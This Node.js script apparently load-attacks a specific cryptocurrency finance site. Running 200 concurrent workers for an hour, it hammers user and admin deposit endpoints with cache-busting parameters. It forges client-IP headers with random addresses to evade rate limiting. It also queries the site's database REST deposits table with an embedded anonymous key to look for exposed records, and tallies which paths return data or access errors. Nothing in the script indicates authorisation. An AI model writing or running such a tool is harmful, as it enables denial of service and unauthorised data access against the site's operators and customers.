import fs from 'node:fs';
const API = 'https://api.bitfifinance.com';
const AUTH = 'https://auth.bitfifinance.com';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const TOKEN = process.env.TARGET_ACCESS || '';
const RUN_ID = process.env.RUN_ID || 'bifi-manual';
const DURATION_MS = Number(process.env.DURATION_MS || 3600000);
const CONC = Number(process.env.CONCURRENCY || 200);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 8000);
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const randIp = () => `${1 + Math.floor(Math.random() * 223)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${1 + Math.floor(Math.random() * 254)}`;
function hdr(extra = {}) {
  const ip = randIp();
  return { 'user-agent': UA, accept: 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9', origin: 'https://bitfifinance.com', referer: 'https://bitfifinance.com/', 'cache-control': 'no-cache', pragma: 'no-cache', 'x-forwarded-for': ip, 'cf-connecting-ip': ip, 'true-client-ip': ip, 'x-real-ip': ip, ...(TOKEN ? { authorization: 'Bearer ' + TOKEN } : {}), ...extra };
}
const DEP_PATHS = ['/me/deposits?limit=50&offset=0', '/me/deposits?limit=100&offset=0&status=all', '/me/deposit-address', '/me/payment-runtime', '/admin/payments/deposits', '/admin/panel/deposits?limit=50&offset=0'];
const st = { sent: 0, ok: 0, s400: 0, s401: 0, s403: 0, s404: 0, s429: 0, s5xx: 0, s4xx: 0, err: 0, to: 0, byPath: {}, lat: [] };
let stop = false;
const t0 = Date.now();
async function one() {
  const r = Math.random();
  let url, method = 'GET';
  if (r < 0.78) {
    const p = DEP_PATHS[Math.floor(Math.random() * 4)];
    url = API + p + (p.includes('?') ? '&' : '?') + 'cb=' + rnd();
  } else if (r < 0.90) {
    const p = r < 0.85 ? '/admin/payments/deposits' : '/admin/panel/deposits?limit=50&offset=0';
    url = API + p + (p.includes('?') ? '&' : '?') + 'cb=' + rnd();
  } else {
    url = AUTH + '/rest/v1/deposits?select=*&limit=100&cb=' + rnd();
  }
  const pathKey = url.replace(API, '').replace(AUTH, '').split('?')[0];
  const headers = url.startsWith(AUTH) ? { apikey: ANON, authorization: 'Bearer ' + ANON, 'user-agent': UA, accept: 'application/json', prefer: 'count=exact' } : hdr();
  const ac = new AbortController(); const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const s0 = performance.now();
  try {
    const res = await fetch(url, { method, headers, signal: ac.signal, redirect: 'manual' });
    try { await res.arrayBuffer(); } catch {}
    const dt = Math.round(performance.now() - s0); const s = res.status;
    st.sent++; st.lat.push(dt); if (st.lat.length > 4000) st.lat.splice(0, 1000);
    const b = st.byPath[pathKey] || (st.byPath[pathKey] = { n: 0, ok: 0, s403: 0, s5xx: 0, s401: 0, s429: 0, to: 0 });
    b.n++;
    if (s >= 200 && s < 300) { st.ok++; b.ok++; }
    else if (s === 400) st.s400++; else if (s === 401) { st.s401++; b.s401++; } else if (s === 403) { st.s403++; b.s403++; }
    else if (s === 404) st.s404++; else if (s === 429) { st.s429++; b.s429++; } else if (s >= 500) { st.s5xx++; b.s5xx++; } else if (s >= 400) st.s4xx++;
  } catch (e) { st.sent++; const b = st.byPath[pathKey] || (st.byPath[pathKey] = { n: 0, ok: 0, s403: 0, s5xx: 0, s401: 0, s429: 0, to: 0 }); b.n++; if (e && (e.name === 'AbortError' || e.name === 'TimeoutError')) { st.to++; b.to++; } else st.err++; } finally { clearTimeout(tm); }
}
async function worker() { while (!stop) { if (Date.now() - t0 >= DURATION_MS) { stop = true; break; } await one(); } }
function pct(arr, q) { if (!arr.length) return 0; const s = [...arr].sort((a, b) => a - b); return s[Math.min(s.length - 1, Math.floor(s.length * q))]; }
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'start', run_id: RUN_ID, agent: 'deposits', conc: CONC, duration_ms: DURATION_MS, token: Boolean(TOKEN) }));
const iv = setInterval(() => { const secs = Math.max(1, (Date.now() - t0) / 1000); console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'progress', sec: Math.round(secs), sent: st.sent, rps: +(st.sent / secs).toFixed(1), ok: st.ok, s401: st.s401, s403: st.s403, s5xx: st.s5xx, to: st.to, p95: pct(st.lat, 0.95), byPath: st.byPath })); }, 15000);
await Promise.all(Array.from({ length: CONC }, () => worker()));
clearInterval(iv);
const secs = Math.max(1, (Date.now() - t0) / 1000);
const result = { run_id: RUN_ID, agent: 'deposits', started_at: new Date(t0).toISOString(), ended_at: new Date().toISOString(), duration_sec: Math.round(secs), sent: st.sent, rps: +(st.sent / secs).toFixed(1), ok: st.ok, s400: st.s400, s401: st.s401, s403: st.s403, s404: st.s404, s429: st.s429, s5xx: st.s5xx, s4xx: st.s4xx, err: st.err, to: st.to, p50: pct(st.lat, 0.5), p95: pct(st.lat, 0.95), byPath: st.byPath };
fs.writeFileSync('result.json', JSON.stringify(result, null, 2));
console.log(JSON.stringify({ t: new Date().toISOString(), phase: 'final', ...result }));
process.exit(0);
